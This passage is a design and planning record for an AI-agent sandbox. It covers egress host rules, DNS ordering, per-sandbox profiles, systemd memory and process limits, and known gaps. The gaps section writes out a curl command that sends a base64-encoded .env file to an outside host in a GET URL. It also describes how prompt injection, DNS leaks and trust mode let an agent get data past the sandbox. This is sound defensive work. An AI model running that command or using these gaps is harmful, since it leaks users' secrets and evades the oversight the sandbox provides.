- First-run noise: the guide carries a copy-paste starter `hosts.allow` for common dev hosts (docs only, not a shipped default). At the end of a run `sbx` prints the hosts allowed in it as one line to paste. No cross-run memory or highlight of earlier allows: it would be "allow always" under another name.
- Run start: `sbx run` prints one summary line from config only, e.g. `hosts: 6 allowed, 2 denied in config; other hosts ask on first contact`.
- No terminal (CI, `--json`, piped): a host on neither list is denied at once with a clear 403 reason, and the end line lists it. Other asks (x, floor, keys) keep today's hold timeout.
- Two asks for one request: a write to a new host asks the host question first (allow for this run, deny); if allowed, the request then gets its usual question. Each keeps its own rule; the floor stays never remembered.
- The question shows host, method and the URL path and query cut to about 200 characters, through `safe()` and card masking, with the full length, so data riding in the first request is visible to the person deciding.

Round 3 (Nov 30, user):

- HTTPS: a host in `hosts.deny` gets 403 at CONNECT. A host on neither list opens its tunnel with no DNS (cert minted only) and asks on the first request inside it, so the question shows the URL; `forward` resolves only after the allow. `checkUpstream` at CONNECT runs only for a host already allowed.
- Library: config key `hosts.unknown: 'ask' | 'deny'`, default `ask`; `sbx run` with no terminal sets `deny`.
- An ask answer covers the exact name only; `*.domain` exists only as a config entry (confirmed round 3).
- Per-sandbox differences come from `--mode` and each run's own answers; `hosts.allow` and `hosts.deny` are read from the one config file at `sbx run` start and shared by every sandbox. Per-sandbox host lists are not built (open idea, no use case yet).
- Per-sandbox policy is its own module right after M14 (M17 below), not part of M14.

POC result (Nov 30, brief `docs/logs/m14-poc-brief.md`, scratchpad `m14poc/`): **GO.** One host decision before `checkUpstream` plus no DNS at CONNECT for a host not yet allowed gave zero lookups for a denied or pending host on all 11 paths. Those paths cover plain HTTP, CONNECT with TLS, plain HTTP in a tunnel, an inner Host other than the CONNECT host, the TCP door, a redirect and a 2 s hold. A `node:dns` spy caught no bypass of the resolver stub. Orchestrator reruns in a real shell: patched 15/15 3x, 0 skipped; the code at 29becb1 fails 12/15. Findings for the build:

- Two decision points, not three. Every call to `forward` sits inside `handleRequest`, and every request, tunnelled ones included, enters `handleRequest` first. So the decision goes in `handleRequest` (before its `checkUpstream`) and in `handleConnect`, and `forward` needs none. Proof: moving the decision after `checkUpstream` in `forward` stayed green (15/15, equivalent mutant), while the same move in `handleRequest` failed 11/15. The one still green was scenario 4, denied at CONNECT by its own check.
- An allowed request runs `checkUpstream` twice, once in `handleRequest` and again in `forward` (stub count 2), not once as the brief said. This predates M14 and is not M14's to change.

- Out of scope: data to a host already allowed (known gap, section 10); the first-contact ask in `trust` (only `hosts.deny` applies there); "allow always" and any cross-run memory.
- POC (module 0, go/no-go): zero DNS lookups for a denied or not-yet-allowed host, one after the allow, measured with a resolver spy across plain HTTP, CONNECT with TLS, plain HTTP in a tunnel, an inner Host different from the CONNECT host, the TCP door and a redirect. Red if the host check lands after `checkUpstream` on any path. Run in a real shell (sockets).

### M17 profiles: a policy per sandbox or group (decided Nov 30, user)

Need: spawn as many sandboxes as wanted; agents with the same goal share one policy, another set or a single agent gets its own (allow or block other things). Today every `sbx run` reads the same `hosts`, `floor` and `secrets`; only `--mode` and each run's answers differ.

- Shape: named profiles in the one config file, `profiles: { "<name>": { ... } }`, chosen per run with `sbx run --profile <name>`. Many sandboxes can share a profile; no `--profile` means the top-level config. No `--config` flag, no second file.
- A profile may set `mode`, `hosts` (`allow`, `unknown`; `deny` add only) and `secrets`. Other keys stay top-level only.
- Safety: a profile can tighten, never loosen the floor; it cannot remove an inherited `hosts.deny` entry, and floor asks hold in every profile.
- Order: its own module right after M14, with its own short interview (merge rules per key, unknown profile name, how `sbx pending` shows the profile) and POC.

Interview (Dec 1, user): a profile is the top-level config plus its own changes.

- Merge per key: `mode`, `hosts.allow`, `hosts.unknown` and `secrets` (the whole map) replace the top-level value when the profile sets them; `hosts.deny` is the union. The `--mode` flag beats the profile.
- The start line and the ask line name the profile.
- One profile per `sbx run`; two agents on one profile are two runs with the same `--profile`. Many profiles sharing one proxy is out (heavier design).
- Out of scope: the library API (only `sbx` learns `--profile`), profile inheritance, a per-profile floor, a default-profile key.
- Errors fail loudly (Dec 1, user): an unknown `--profile` name exits 2 and lists the defined ones, never falls back; the top level applies only when no `--profile` is given. A bad profile blocks every run, picked or not. A `fromEnv` secret must be set only if the run's effective secrets use it.
- `sbx pending` from another terminal does not show the profile in this module (the ask file is written by the library, which does not know profiles); the run's own terminal does.
- POC (module 0): two concurrent runs with different profiles each enforce only their own rules. Brief `docs/logs/m17-poc-brief.md`.

POC result (Dec 1, scratchpad `m17poc/`): **GO.** Two real `sbx run --name a --profile web` and `--name b --profile strict` started together (asserted overlap, 2.5-3.5 s shared) each enforced only their own hosts, secrets and mode: the upstream saw `web-real` from a, `strict-real` from b, never the top-level secret, and each `gate.jsonl` held only its own requests. Orchestrator reruns in a real shell: patched 12/12 3x, 0 skipped; code at e039086 fails 11/12 (the one pass has no `profiles` key). Mutations, each red as expected: deny replaced instead of unioned (scenarios 1 and 3), secrets merged per name (1 and 7), profile mode beating `--mode` (4). Findings for the build:

- The whole merge fits in `resolveConfig`; it is the only config reader on the run path (`src/cli.js:224`; `launcher.js` uses only `configPath`).
- The `fromEnv` check moves from `loadConfig` to the effective secrets in `resolveConfig`; `test/config.test.mjs` cases that expect `loadConfig` to throw must move with it.
- A bad profile blocks every run, picked or not (validated at load like every other key).
- Mode shows on the start line only for `trust`; the build adds the profile name (and mode) to the start line and the ask line.
- Tests with `--name` must leave `SBX_RUNTIME` unset and keep runtime paths under 107 bytes.

### M18 resource limits: a size limit per sandbox (decided Dec 2, user)

Need: today a fork bomb or a memory hog inside a sandbox is bounded only by the host's user limits (section 10), so one runaway agent can freeze the laptop or server, and the host's OOM killer may kill the user's own programs instead.

Facts (Dec 2, orchestrator, this laptop: Fedora 44, systemd 259, bwrap 0.12, cgroup v2 with `cpu io memory pids` delegated to the user manager):

- Node has no `setrlimit`; `RLIMIT_AS` breaks V8 and `RLIMIT_NPROC` counts every process of the uid (127k here), so rlimits cannot cap one sandbox.
- `systemd-run --user --scope -p MemoryMax=64M -p TasksMax=20 -- bash ...` set `memory.max=67108864` and `pids.max=20` on its scope, and the 21st fork failed. No new dependency.
- Measured use: one Claude Code session peaks at 390-560 MB with about 13 processes (7 live sessions); the full barebox suite inside a scope peaked at 611 MB and 178 processes (773/773). Worst case seen together: about 1.2 GB and 190 processes. 32 sessions of history are mostly git, grep, sed and cat; the suite is the heaviest job.

Decisions (Dec 2, user):

- Limit memory and process count per sandbox; CPU stays unlimited (an over-limit CPU only slows, it never takes the host down).
- Defaults, set well above measured use so real work never meets them: processes 2000 (about 10x). Memory (revised Dec 2, user, after the POC; replaces the 4 GB soft / 6 GB hard pair): 4 GB of RAM (`MemoryMax`, about 3x the measured worst case) plus up to 2 GB of swap where the host has swap (`MemorySwapMax`), so a box is killed past 6 GB in all, or past 4 GB on a host with no swap. No separate soft limit: the swap stage is the slow-down. The 4 GB is never more than half the host's RAM (a 4 GB host gives 2 GB RAM + 2 GB swap). Unlimited swap is refused on purpose: a runaway would thrash the disk, slow the whole host and use up the swap the user's own programs rely on.
- One config key, `limits: { memoryMB, swapMB, programs }`, top level only. `swapMB: 0` is allowed and means no swap: the box is killed as soon as it passes `memoryMB` (Dec 2, user). `memoryMB` and `programs` must be positive. A real memory kill through `sbx` on the laptop was skipped (Dec 2, user): the home server already proved it with the built code, and each kill pops a desktop notice.
- Mechanism: wrap bwrap in a systemd user scope; the scope holds the agent and all its children, the proxy stays outside.
- Where limits cannot be set (no systemd user session: some WSL2 setups, containers, root without a user session), run anyway and say so on the start line: `limits: off (<reason>)`.
- `sbx run` reports at the end which limit was hit, if any.
- Limits are per sandbox: many busy sandboxes can still add up past the host's RAM. This module stops one runaway, not many busy agents.
- Out of scope: CPU, disk space, network speed, per-profile limits, a total limit across sandboxes.
- POC (module 0, go/no-go): the riskiest assumption is that one mechanism works on this laptop, a Fedora home server over ssh with no desktop session (the user runs a script and pastes the output), and the GitHub Actions Ubuntu runner. It also checks that the soft limit slows instead of killing, a fork bomb stops at the process limit, a real Claude Code session plus the suite runs normally inside the defaults, the hit limit can be read back, and how long the scope adds to `sbx run` start.

POC result (Dec 2, brief `docs/logs/m18-poc-brief.md`, scratchpad `m18poc/`): **GO on this laptop**; the home server and the GitHub runner are not yet run. Rerun by the orchestrator where marked.

- Wrap: `systemd-run --user --scope -q -p MemoryHigh -p MemoryMax -p MemorySwapMax=0 -p TasksMax -- /usr/bin/env -i PATH=/usr/bin:/bin <bwrap ...>`, systemd-run spawned with only `PATH` and `XDG_RUNTIME_DIR`. Inside, `/proc/1/environ` is only `PATH` and `/run/user` does not exist (orchestrator rerun); without `env -i` it leaks `XDG_RUNTIME_DIR` and `INVOCATION_ID`. The agent cannot reach the user bus even with a forged `XDG_RUNTIME_DIR`. The `sbx` process stays outside the scope; SIGKILL of `sbx` empties the scope within 3 ms.
- Swap: with swap on, `MemoryMax` alone does not kill, it pushes the box into swap (orchestrator rerun: 128 MB in a 64 MB box survived, exit 0; with `MemorySwapMax=0`, killed). So the swap allowance must be bounded (decision above: 2 GB). Tests prove the kill with small limits and `MemorySwapMax=0` for the test box only, never by turning swap off on the host.
- Read-back: the scope's cgroup files vanish when it ends. `sbx` polls `pids.events` (max) every 50 ms during the run, found via the child's `/proc/<pid>/cgroup`; a memory kill is read after exit from the failed unit, `Result=oom-kill` (orchestrator rerun), then `reset-failed`. End lines: `limits: none hit` or `limit hit: memory (killed), processes (N refused)` (each part only when hit; no soft limit, so no throttle line).
- Real work at the defaults: the suite behaves the same with and without the scope (peak 740 MB, 189 processes); `claude -p` in `--mode trust` exit 0 (peak 394 MB, 77 processes).
- Fork bomb at 2000: stopped at exactly 2000; a host-side `true` took at most 49 ms; `sbx` ended cleanly and reported the limit.
- Fallback: no `XDG_RUNTIME_DIR`, no bus socket, or a failed 5 s `systemd-run --user --scope true` preflight each give `limits: off (<reason>)` and an unlimited run.
- Cost: no measurable start cost (`sbx run -- true` median 862 ms with vs 872 ms without, 10 runs each); the preflight alone is ~20 ms.
- Half-RAM rule: 4 GB host gives 2048/2048 MB, 8 GB gives 4096/4096; soft and hard come out equal on small hosts.
- GitHub `ubuntu-latest` runner (Dec 2, throwaway branch `m18-probe-ci`, workflow run 46845230958): **GO as-is.** Ubuntu 26.04.1, systemd 259, cgroup v2, a user manager already running for `runner` (linger on, `XDG_RUNTIME_DIR` set, `cpu memory pids` delegated), no swap. `pids.max` 20 held; a 128 MB program in a 64 MB box was killed with `Result=oom-kill`; the no-swap path printed "skipped: no swap". So CI can test real limits with no skips.
- Final probe (`probe.sh`, MemoryMax + MemorySwapMax, no MemoryHigh) on this laptop: 64 MB RAM + 0 swap kills a 128 MB program; 64 MB RAM + 64 MB swap keeps a 100 MB program alive and kills a 200 MB one, each with `Result=oom-kill`. The kill's exit code varies (137 or 143); `Result=oom-kill` is the signal to read.
- Home server (Dec 2, user ran `probe.sh` over ssh): Fedora 43 (Xfce), systemd 258, cgroup v2, 16 GB RAM, 8 GB swap, `Linger=no` but a user manager present during the ssh login, `cpu memory pids` delegated. **GO for the process limit and the kill**: `pids.max` 20 held; 128 MB in 64 MB + 0 swap killed (`Result=oom-kill`); 200 MB in 64 + 64 killed. **Not as on the laptop**: the 100 MB program in 64 MB RAM + 64 MB swap was killed, not spilled into swap. Found (Dec 2, orchestrator over ssh): the server's only swap is zram (compressed RAM, 168 MB of 8 GB used); the laptop's zram is full, so its swap goes to a disk partition. A program that **holds** 100 MB in 64 MB RAM + 64 MB swap survives on the server, with 41-44 MB in swap, for both `a` and random data. The probe's hog **streams** data through churning buffers (`head | tr | tail -c`); on zram that drove swap use far past the data (80 MB program: 62 MB in swap; 100 MB: killed). So the swap allowance works for real programs; streaming churn on zram can use it up early. Why zram counts it so is unproven. It fails safe: the kill can come earlier, never later than decided. Known gap (Dec 2, user): on a host with `Linger=no`, a sandbox left running in tmux may be stopped when the user logs out, since its scope lives under the user manager; untested. `loginctl enable-linger <user>` avoids it.
- Memory bench on m18 (Dec 2, 12:51-12:56 UTC, load under 15, one run, swapMB 0 change in the tree): 40 agents worst case 211.7 MB (gate 245, inside the 205-245 range), walls 7.8-8.1 MB per sandbox, PASS. Drift at 20 agents +2.9 MB over 7200 requests, within the +0.8 to +4.8 MB spread of earlier runs (docs/logs/findings.md). M18 adds no proxy memory: the proxy runs outside the scope.
- Orphaned box (Dec 2, found by /root-cause, decided by the user): bubblewrap 0.12.0 arms `--die-with-parent` a few ms into its own startup. Plain bwrap whose parent is SIGKILLed 1-6 ms after spawn is orphaned (23/120, 18/90); from about 7 ms on, never. An orphan's agent runs on with no proxy (no network) inside its scope; when the agent ends, the sandbox's pid 1 stays while any child lives (socat), so the scope stays. Decision: in M18, the in-box start script also checks that the proxy socket accepts a connection (a dead `sbx` refuses at once); on any failed check it stops socat and exits 99, so pid 1, socat and the scope all end. The check runs after bwrap's window, so it catches a death inside it. Out of scope: changing bwrap, the existing 5 s door wait. POC first: cost per start, no audit line or proxy side effect from the bare connect, an orphan ends fully. The test that hit the window (SIGKILL test) was fixed in 1753e24.
- Desktop side effect: every kill in a user scope makes KDE show "terminated ... because the system is low on memory", even for a box's own limit. The build names the scope after the sandbox (`barebox-<name>.scope`, with a description saying it is a barebox sandbox limit) so the notice says what it was.
- Found on the way, not M18: inside `sbx run`, the suite shows 2 fail and 1 skip in `test/named.test.mjs` (directory-ownership tests), with or without the scope.

### M16 open question (Nov 10)

Resolved Nov 29 (user): option (a). rwxlite reaches barebox through rwxmap as a pin bump like M8, whenever rwxmap ships it; option (b) is dropped because it breaks the runtime dependency rule. The text below is the Nov 10 record.

rwxlite is a small classifier (0.3.1 on npm, 132 KB, no dependencies) that letters an API operation from its spec text (docs/archive/agent-sandbox-prd.md:747). Two ways to use it:

- (a) Through rwxmap: rwxmap uses rwxlite at label-build time, and barebox keeps reading rwxmap labels. Keeps the runtime dependency rule (bareguard and rwxmap only) (docs/archive/agent-sandbox-prd.md:748).
- (b) On its own: barebox calls rwxlite per request and drops rwxmap. This changes the runtime dependency rule. rwxlite reported (Nov 3) that it reads only spec operation text, never live URLs or bodies; lettering from method plus path alone is untested (docs/archive/agent-sandbox-prd.md:749).
- POC before deciding: letter the same requests both ways (Demo A, Demo B, a real Claude Code run) and compare against hand labels, plus the per-request cost in ms (docs/archive/agent-sandbox-prd.md:750).

### Not sorted into the M8-M16 order

| Item | Note |
|---|---|
| macOS walls | `sandbox-exec` profile plus APFS clone (`cp -c`) for undo. No Mac available; needs a test machine (borrowed Mac or macOS CI runner). About 1-1.5 days. |
| Windows | Via WSL2. A test run of the Linux build. |
| Body placeholder swap | For cards, for example `{{CARD}}` in a form body. |
| Per-step snapshots | Per-step undo of the upper layer. |
| Phone push approvals | |
| Landlock / seccomp hardening | |
| GraphQL / gRPC parsing | |
| Llama end-of-run summary | Plain-language summary of the diff and audit log, flags off-task changes; model output treated as untrusted. Optional. |
| Go proxy rewrite | Verdict below. |
| URL data check (parked Nov 3; dropped Nov 29, user: now a known gap in section 10) | Closes the bulk case of "data in a GET" (section 10). A mark like `cardLike`: a request whose query or path is longer than N bytes, or holds an unbroken base64/hex run of M+ characters, asks in every mode (a mark only adds an ask, so no bareguard change). Sizing first: set N and M from real traffic, using the Demo A audit plus a Claude Code `sbx run` audit, and list the longest legitimate URLs (signed S3 links, OAuth redirects, page cursors). The test must show the `base64 .env` GET red today, asking after, and a Claude Code run with zero new asks. It does not stop data sent in small pieces; docs say "large data in a URL asks", not "closed". Estimate about half a day. |
| First-contact host ask plus DNS after the gate (now M14, plan Nov 29: host check before DNS) | Closes the small-pieces case: the first request to a host new in this run asks (in `ask` and `auto`; model endpoints and secret-bound hosts exempt). Needs "DNS resolves before the gate" (section 10) fixed first, or a hostname leaks before the ask. |
| Model call key check | Model endpoints go free only with the run's own secret placeholder, else `x` (section 10). |
| Letter accuracy (rwxmap with rwxlite) | Replaces "letter by method" for APIs with a spec: POST reads and AWS-style `?Action=` GETs (rwxlite, Nov 3: label recipe 98.5% on GETs, 93% on POSTs; model not yet evaluated; TF-IDF baseline about 1.5 ms per call). Spec-only: no help for hosts without a spec or body-dependent RPC (GraphQL, JSON-RPC). Does not close the leaks. |

(docs/archive/agent-sandbox-prd.md:753-769)

**Go verdict, verbatim** (docs/archive/agent-sandbox-prd.md:798-800):

> Verdict: Node, with no real contest. Go wins on memory and shipping. Node wins on reuse, and that reuse turns out to be large. Go could come back later as a rewrite of just the proxy, if measurements ever show memory is the bottleneck.

## Next: post-hackathon feedback (decided Nov 5)

Build order is the M8-M16 table above (docs/archive/agent-sandbox-prd.md:773). Two pieces of public feedback (Nov 4-5, recorded in `docs/logs/findings.md`) set the order of work (docs/archive/agent-sandbox-prd.md:775):

- **(a) Strengthen the floor.** "Forcing payments and emails to always prompt for confirmation is a must-have safety feature", so pay and send ask in every mode.
- **(b) Fix the read channel.** For an agent the risky bucket is often `r`, not `x`; a prompt injection can turn a GET into exfiltration.

Build order for both: section 9, M8-M16 (by dependency).

### (a) Pay and send always ask (the floor)

Today the floor is a card number in a body of 64 KB or less, or one of four payment path fragments. An email is `x`: it asks in `ask` and `auto` and goes out free in `trust` (Demo A's email was held only because the run was in `auto`) (docs/archive/agent-sandbox-prd.md:777).

| # | Item | Spec |
|---|---|---|
| a1 | Send floor (as built Nov 29: the `floor.send` list you write, no built-in list; see the M11 decisions rows) | A `sendLike` mark asks in every mode, `trust` included, for known email and messaging send endpoints, matched by host and path from a short built-in list (for example SendGrid `/v3/mail/send`, Mailgun `/messages`, Postmark `/email`, Amazon SES `SendEmail`, Resend `/emails`, Gmail `users.messages.send`, Slack `chat.postMessage` and `hooks.slack.com`, Discord webhooks, Twilio `Messages`). Extendable from the one config file. A mark only adds an ask, so no bareguard change. SMTP and other non-HTTP traffic stay denied. Sizing first: list the endpoints the demos and a real Claude Code run actually hit. |
| a2 | Payment domains (as built Nov 29: the `floor.pay` list you write) | The same mark mechanism for known payment API hosts (Stripe, PayPal, Adyen, Square and similar), on any path. Closes "Payment domains are not built" (section 10). |
| a3 | Exact effect in the question | For a floor ask, the question names the recipient, amount and currency read from the request body (`to`, `amount`, `currency` and the vendor's equivalents), not from anything the agent says. Today it shows method, URL and a masked 4 KB preview. |
| a4 | Proof | Tests: each mark asks in `trust`, shown red against today's code. Demo A and Demo B gain a cell: the email asks in `trust`. |

(docs/archive/agent-sandbox-prd.md:779-784)

### (b) Fix the read channel

In order, because each depends on the one before (docs/archive/agent-sandbox-prd.md:786):

| # | Item | Spec |
|---|---|---|
| b1 | DNS after the gate | Now lives in M14 as host-check-before-DNS (plan Nov 29): the host decision runs on the name before `checkUpstream`; no deferred-DNS socket rework. Was: resolve only after the gate decides; for CONNECT, after the first request in the tunnel is decided (section 10). |
| b2 | URL data check | Dropped Nov 29 (user); known gap in section 10. Was: a long query or path, or a long base64/hex run, asks in every mode. Thresholds sized from real traffic first (spec in the "Not sorted" table above). |
| b3 | First-contact host ask | The first request to a host new in this run asks, an allowlist built as you go. |
| b4 | Egress allowlist | Superseded Nov 10 by the M14 design above: the list lives under the `hosts` config key (`allow` and `deny`), and a host on neither list gets the first-contact ask instead of a deny (docs/archive/agent-sandbox-prd.md:733-746, 793). |
| b5 | Say what is not covered | README Known limits gains one plain sentence: until b1-b3 land, injected instructions that only read and send data out through URLs are not covered in any mode. Docs only; can ship before the code. |

(docs/archive/agent-sandbox-prd.md:788-794)


Also noted from the feedback, not scheduled: scope a secret per tool (rwxmap operation), not only per host. Every swap is already logged (`verdict: "secret"`, no value) (docs/archive/agent-sandbox-prd.md:796).

## 10. Known gaps

- **Writes over sockets escape the overlay.** A local Postgres or Docker daemon is not a file (docs/archive/agent-sandbox-prd.md:804).
- **Commit conflicts.** If the user edits the same files during a run, the undo layer flags the conflict. It does not merge (docs/archive/agent-sandbox-prd.md:805).
- **Held requests can time out on the server side.** Holding happens before forwarding, so only the agent's client waits (docs/archive/agent-sandbox-prd.md:806).
- **Card numbers in bodies over 64 KB are not checked.** Such bodies stream through with the normal letter and mode decision. Checking and denying them would break large uploads, because random 16-digit ids pass Luhn about 1 time in 10 (docs/archive/agent-sandbox-prd.md:807).
- **`br` and `zstd` request bodies are not decoded; a card inside one is not found** (backlog, section 9).
- **Stacked encodings (`gzip, gzip`, `gzip, br`) are not decoded; a card inside one is not found.** The body is scanned as sent, so only the compressed outer layer is checked, while the server decodes every layer. Only a deliberate sender stacks encodings (decided Nov 11: no decode, gzip and deflate only).
- **A gzip body with bytes after its member (trailing garbage) is not decoded by Node's zlib; it is scanned as sent, so a card inside the compressed member is not found.** Only a deliberate sender makes such a body.
- **Raw deflate sent as `deflate` is not decoded** (removed Nov 11 after it misread plain JSON). A body without the zlib header fails to decode and is scanned as sent, so a card inside a genuine raw-deflate body is not found. Only old or broken clients send raw deflate under that label.
- **API keys or passwords inside a body still appear in the 4 KB preview** (ask file only; the audit file holds no preview). Card numbers are masked. bareguard's redaction covers common token shapes once it lands. barebox builds no scrubber of its own (docs/archive/agent-sandbox-prd.md:808).
- **Gate decision lines keep the URL as sent (found Nov 30).** barebox's own audit lines (deny, hold, body and the like) mask userinfo and card numbers in `url`. bareguard's `gate`, `hold` and `approval` lines record the request URL unmasked. bareguard's `secrets.patterns` can't run a Luhn check, and it keeps a match's first 4 characters, so barebox can't apply its mask there. Closing this needs a function-redactor hook upstream (to be asked of the guard session), then a pin bump.
- **Payment domains are yours to list** (built Nov 29, M11). barebox ships no built-in payment or send domains: a fresh install asks only for the four path fragments and card numbers, and a request to a payment domain you did not list under `floor` is decided by its letter and the mode (docs/archive/agent-sandbox-prd.md:809).
- **Held bodies add up on disk.** Each agent has one parked body of up to 50 MB (`heldBodyMaxMB`) in `<runtime>/held`, so 40 agents can hold 2 GB; the runtime defaults to a temp dir, often a RAM-backed tmpfs. There is no total cap. The proxy memory budget (about 205-245 MB over HTTPS, set Nov 2, replacing 145-175 MB) does not count it (docs/archive/agent-sandbox-prd.md:810).
- **Certificate pinning breaks inspection.** Out of scope (docs/archive/agent-sandbox-prd.md:811).
- **Data in a GET leaves free in every mode (found Nov 3, reproduced).** `r` is free by design, but the URL carries data to any host that resolves: in `ask` mode, `curl "https://httpbin.org/anything/pixel.gif?d=$(base64 .env)"` delivered the file with 0 asks. Demo B's attacker host is `attacker.invalid`, refused only as unresolvable, so it never covered this. Options considered: ask on first contact with a new host per run; treat a large or high-entropy query as `x`; a free-read host list with the rest asking in `ask`. Decided Nov 3 (user): known limit for the hackathon release. Nov 5 (user): next after the floor work. The first-contact option needs the DNS fix below (docs/archive/agent-sandbox-prd.md:812). M14 closes this for hosts you never chose, in `ask` and `auto` (a first request to a new host asks, showing the capped URL, before any data leaves). It stays open for data sent to a host you allowed (`hosts.allow` or an answer) and for every host in `trust`.
- **DNS resolves before the gate (found Nov 3, code-verified, not observed on the wire).** `checkUpstream` resolves the hostname on arrival (in `handleRequest` for plain HTTP, in `handleConnect` at CONNECT), before the gate decides. Data encoded in a hostname reaches the attacker's name server even when the request is then held or denied, in every mode. Fix: decide first, resolve after; for CONNECT, resolve when the first request in the tunnel is decided. Decided Nov 3 (user): known limit for the hackathon release; the fix is planned after it (docs/archive/agent-sandbox-prd.md:813). M14 runs the host decision before `checkUpstream` at the plain-HTTP and CONNECT doors, so a name on `hosts.deny`, or on no list in `ask`/`auto`, is not resolved before a person decides; a tunnel to an unknown host opens with no DNS and asks on its first inner request. It stays open for hosts you allowed (resolved at once) and for `trust`, where unknown hosts pass and resolve.
- **Bulk data in a GET URL to a host you allowed is not checked (decided Nov 29, user).** The URL data check (old M15) is dropped: it only backed up M14 for hosts already allowed, and a guessed length threshold asks in every mode, `trust` included, so signed S3 links, OAuth redirects and page cursors would raise false asks. Docs say so; never claim it closed.
- **Model endpoints are open in `trust` (M12, Nov 30).** A built-in model call is free only with the run's own placeholder or a key you allowed in this run; any other key asks once in `ask` and `auto`. `trust` lets it through, `localLlm` servers are not checked, and a model API labelled `r` by a label goes out free with any key.
- **A model API labelled `r` is still card-scanned** (found Nov 3). Only the built-in endpoints and `localLlm` skip the card floor (`modelTools`). With a card number anywhere in the conversation, every later call to a labelled model API (Baseten in Demo A) is held (docs/archive/agent-sandbox-prd.md:815).
- **A Node install dir that contains the runtime shows `asks/` and other agents' sockets inside** (ledger, reproduced Nov 1). Rare layout. Fix: refuse such a runtime, or mask it under the Node bind (docs/archive/agent-sandbox-prd.md:816).
- **Better letters do not close these leaks.** A request classifier (rwxmap labels, or the rwxlite model in training) makes `r`/`w`/`x` more accurate per operation and can mark payment APIs. It cannot fix the leaks above: a GET carrying data is still a read, a model call is still `r`, and DNS order, the `~/.claude` mask and the Node bind are not about letters. Those need policy or proxy changes (docs/archive/agent-sandbox-prd.md:817).
- **No resource limits (found Nov 30, risk map).** barebox sets no rlimit, cgroup or seccomp (`src/launcher.js`); a fork bomb or a memory hog inside is bounded only by the host's user limits. Module M18 (decided Dec 2, section 9).
- **Limits and logout (M18, Dec 2).** On a host without linger (`loginctl show-user $USER -p Linger` = no), a sandbox left running in tmux after logout may be stopped with the user manager; untested. `loginctl enable-linger <user>` avoids it. Limits are per sandbox, so many busy sandboxes can still add up past the host's RAM.
- **Secret files not on the mask list, and unix sockets under $HOME or the project, are reachable (found Nov 30, risk map).** $HOME is bound read-only with about 20 credential paths masked; a project `.env` or `~/.config/<other>` reads fine, and a read-only bind does not stop connect(2) on a socket. Read-allowlist mounts were not taken (section 9).
- **The proxy sees traffic, not intent.** Every API needs a mapping. File edits and local stdio MCP servers never touch the network; the undo layer and locked paths cover files. An MCP server running outside the sandbox with its own credentials is a hole (docs/archive/agent-sandbox-prd.md:818).
